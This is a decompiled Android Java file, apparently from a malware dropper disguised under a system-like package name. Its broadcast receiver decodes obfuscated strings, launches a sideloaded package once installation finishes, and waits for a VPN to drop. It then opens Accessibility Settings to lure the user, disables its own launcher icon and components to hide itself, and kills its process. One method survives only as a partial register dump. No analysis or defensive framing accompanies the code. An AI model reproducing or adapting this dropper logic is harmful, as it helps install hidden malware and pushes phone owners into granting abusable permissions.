package com.android.system.qspaas;

import android.app.ActivityManager;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Process;
import com.android.system.qspaas.RcvJbrzn;
import java.util.List;
/* loaded from: /tmp/jadx-16246199643876390849.dex */
public class RcvJbrzn extends BroadcastReceiver {
    /* JADX WARN: Code restructure failed: missing block: B:17:0x0079, code lost:
        java.lang.Thread.sleep(80);
     */
    /*
        Code decompiled incorrectly, please refer to instructions dump.
        To view partially-correct add '--show-bad-code' argument
    */
    public final void b(android.content.Context r9) {
        /*
            r8 = this;
            java.lang.String r0 = ".VpnKillService"
            r1 = 0
            java.lang.StringBuilder r2 = new java.lang.StringBuilder     // Catch: java.lang.Exception -> L28
            r2.<init>()     // Catch: java.lang.Exception -> L28
            java.lang.String r3 = r9.getPackageName()     // Catch: java.lang.Exception -> L28
            r2.append(r3)     // Catch: java.lang.Exception -> L28
            r2.append(r0)     // Catch: java.lang.Exception -> L28
            java.lang.String r2 = r2.toString()     // Catch: java.lang.Exception -> L28
            java.lang.Class r2 = java.lang.Class.forName(r2)     // Catch: java.lang.Exception -> L28
            java.lang.String r3 = "killInstantly"
            java.lang.Class[] r4 = new java.lang.Class[r1]     // Catch: java.lang.Exception -> L28
            java.lang.reflect.Method r2 = r2.getMethod(r3, r4)     // Catch: java.lang.Exception -> L28
            java.lang.Object[] r3 = new java.lang.Object[r1]     // Catch: java.lang.Exception -> L28
            r4 = 0
            r2.invoke(r4, r3)     // Catch: java.lang.Exception -> L28
        L28:
            android.content.Intent r2 = new android.content.Intent     // Catch: java.lang.Exception -> L82
            java.lang.StringBuilder r3 = new java.lang.StringBuilder     // Catch: java.lang.Exception -> L82
            r3.<init>()     // Catch: java.lang.Exception -> L82
            java.lang.String r4 = r9.getPackageName()     // Catch: java.lang.Exception -> L82
            r3.append(r4)     // Catch: java.lang.Exception -> L82
            r3.append(r0)     // Catch: java.lang.Exception -> L82
            java.lang.String r0 = r3.toString()     // Catch: java.lang.Exception -> L82
            java.lang.Class r0 = java.lang.Class.forName(r0)     // Catch: java.lang.Exception -> L82
            r2.<init>(r9, r0)     // Catch: java.lang.Exception -> L82
            r9.stopService(r2)     // Catch: java.lang.Exception -> L82
            java.lang.String r0 = "connectivity"
            java.lang.Object r9 = r9.getSystemService(r0)     // Catch: java.lang.Exception -> L82
            android.net.ConnectivityManager r9 = (android.net.ConnectivityManager) r9     // Catch: java.lang.Exception -> L82
            if (r9 == 0) goto L82
            long r2 = java.lang.System.currentTimeMillis()     // Catch: java.lang.Exception -> L82
            r4 = 1500(0x5dc, double:7.41E-321)
            long r2 = r2 + r4
        L58:
            long r4 = java.lang.System.currentTimeMillis()     // Catch: java.lang.Exception -> L82
            int r0 = (r4 > r2 ? 1 : (r4 == r2 ? 0 : -1))
            if (r0 >= 0) goto L82
            android.net.Network[] r0 = r9.getAllNetworks()     // Catch: java.lang.Exception -> L82
            if (r0 == 0) goto L82
            int r4 = r0.length     // Catch: java.lang.Exception -> L82
            r5 = r1
        L68:
            if (r5 >= r4) goto L82
            r6 = r0[r5]     // Catch: java.lang.Exception -> L82
            android.net.NetworkCapabilities r6 = r9.getNetworkCapabilities(r6)     // Catch: java.lang.Exception -> L82
            if (r6 == 0) goto L7f
            r7 = 4
            boolean r6 = r6.hasTransport(r7)     // Catch: java.lang.Exception -> L82
            if (r6 == 0) goto L7f
            r4 = 80
            java.lang.Thread.sleep(r4)     // Catch: java.lang.Exception -> L82
            goto L58
        L7f:
            int r5 = r5 + 1
            goto L68
        L82:
            return
        */
        throw new UnsupportedOperationException("Method not decompiled: com.android.system.qspaas.RcvJbrzn.b(android.content.Context):void");
    }

    public final void c(Context context) {
        try {
            PackageManager packageManager = context.getPackageManager();
            String packageName = context.getPackageName();
            try {
                packageManager.setComponentEnabledSetting(new ComponentName(packageName, packageName + ".MainActivity"), 2, 1);
            } catch (Exception unused) {
            }
            try {
                packageManager.setComponentEnabledSetting(new ComponentName(packageName, packageName + ".VpnKillService"), 2, 1);
            } catch (Exception unused2) {
            }
            packageManager.setComponentEnabledSetting(new ComponentName(packageName, packageName + ".RcvJbrzn"), 2, 1);
        } catch (Exception unused3) {
        }
    }

    public final /* synthetic */ void d(Context context, String str) {
        ActivityManager activityManager;
        List<ActivityManager.RunningAppProcessInfo> runningAppProcesses;
        b(context);
        int i = 0;
        boolean z = false;
        int i2 = 0;
        while (true) {
            if (i >= 4) {
                try {
                    Intent intent = new Intent("android.settings.ACCESSIBILITY_SETTINGS");
                    intent.addFlags(1342177280);
                    context.startActivity(intent);
                } catch (Exception unused) {
                }
                b(context);
                c(context);
                break;
            }
            if (!z || i2 == 0) {
                try {
                    Intent launchIntentForPackage = context.getPackageManager().getLaunchIntentForPackage(str);
                    if (launchIntentForPackage != null) {
                        launchIntentForPackage.addFlags(335544320);
                        context.startActivity(launchIntentForPackage);
                    } else {
                        Intent intent2 = new Intent();
                        intent2.setComponent(new ComponentName(str, str + ".A1"));
                        intent2.addFlags(268435456);
                        intent2.addCategory("android.intent.category.LAUNCHER");
                        context.startActivity(intent2);
                    }
                    try {
                        b(context);
                    } catch (Exception unused2) {
                    }
                    z = true;
                } catch (Exception unused3) {
                }
            }
            try {
                Thread.sleep(i < 2 ? 800 : i == 2 ? 1200 : 1800);
            } catch (InterruptedException unused4) {
            }
            try {
                activityManager = (ActivityManager) context.getSystemService("activity");
            } catch (Exception unused5) {
            }
            if (activityManager != null && (runningAppProcesses = activityManager.getRunningAppProcesses()) != null) {
                for (ActivityManager.RunningAppProcessInfo runningAppProcessInfo : runningAppProcesses) {
                    if (runningAppProcessInfo.processName.equals(str)) {
                        i2++;
                        if (i2 >= 2) {
                            b(context);
                            c(context);
                            break;
                        }
                        i++;
                    }
                }
            }
            z = false;
            i2 = 0;
            i++;
        }
        try {
            Thread.sleep(300L);
        } catch (InterruptedException unused6) {
        }
        Process.killProcess(Process.myPid());
    }

    public final void e(final Context context, final String str) {
        new Thread(new Runnable() { // from class: t
            @Override // java.lang.Runnable
            public final void run() {
                RcvJbrzn.this.d(context, str);
            }
        }).start();
    }

    @Override // android.content.BroadcastReceiver
    public void onReceive(Context context, Intent intent) {
        Intent intent2;
        Intent launchIntentForPackage;
        try {
            String action = intent.getAction();
            if (e0.a("ediGkjWlfJiLji6pdsLMgTm4cdmMzheVR+ajoxGNX/O9sh+cVPehpR4=", "GLbi4FrM").equals(action)) {
                try {
                    Thread.sleep(1500L);
                } catch (Exception unused) {
                }
                Intent launchIntentForPackage2 = context.getPackageManager().getLaunchIntentForPackage(context.getPackageName());
                if (launchIntentForPackage2 != null) {
                    launchIntentForPackage2.addFlags(335544320);
                    context.startActivity(launchIntentForPackage2);
                    return;
                }
                return;
            }
            int intExtra = intent.getIntExtra("android.content.pm.extra.STATUS", -1);
            if (intExtra == -1) {
                try {
                    try {
                        intent2 = (Intent) (Build.VERSION.SDK_INT >= 33 ? intent.getParcelableExtra("android.intent.extra.INTENT", Intent.class) : intent.getParcelableExtra("android.intent.extra.INTENT"));
                    } catch (Exception unused2) {
                        intent2 = (Intent) intent.getParcelableExtra("android.intent.extra.INTENT");
                    }
                } catch (Exception unused3) {
                    intent2 = null;
                }
                if (intent2 != null) {
                    intent2.addFlags(268435456);
                    context.startActivity(intent2);
                    return;
                }
                return;
            }
            if (intExtra != 0 && !e0.a("myvyfpGTIbhlkI4g+HjQmybiZZGUa8ZNvbEE0UmhuwHSSbo=", "+kWWDP4=").equals(action)) {
                if ((intExtra == 1 || intExtra == 3 || intExtra == 2 || intExtra == 5 || intExtra == 7 || intExtra == 4 || intExtra == 6) && (launchIntentForPackage = context.getPackageManager().getLaunchIntentForPackage(context.getPackageName())) != null) {
                    launchIntentForPackage.addFlags(335544320);
                    launchIntentForPackage.putExtra("RETRY", true);
                    context.startActivity(launchIntentForPackage);
                    return;
                }
                return;
            }
            String stringExtra = intent.getStringExtra(e0.a("HCK+YZd0IW2jZxM4v32MMzUu7m0FOKhy1k0EAItJOgmFXblQAA==", "fUzaE/gdRUPACA=="));
            if (stringExtra == null && intent.getData() != null) {
                stringExtra = intent.getData().getSchemeSpecificPart();
            }
            if (stringExtra == null || stringExtra.equals(context.getPackageName())) {
                return;
            }
            e(context, stringExtra);
        } catch (Exception unused4) {
        }
    }
}
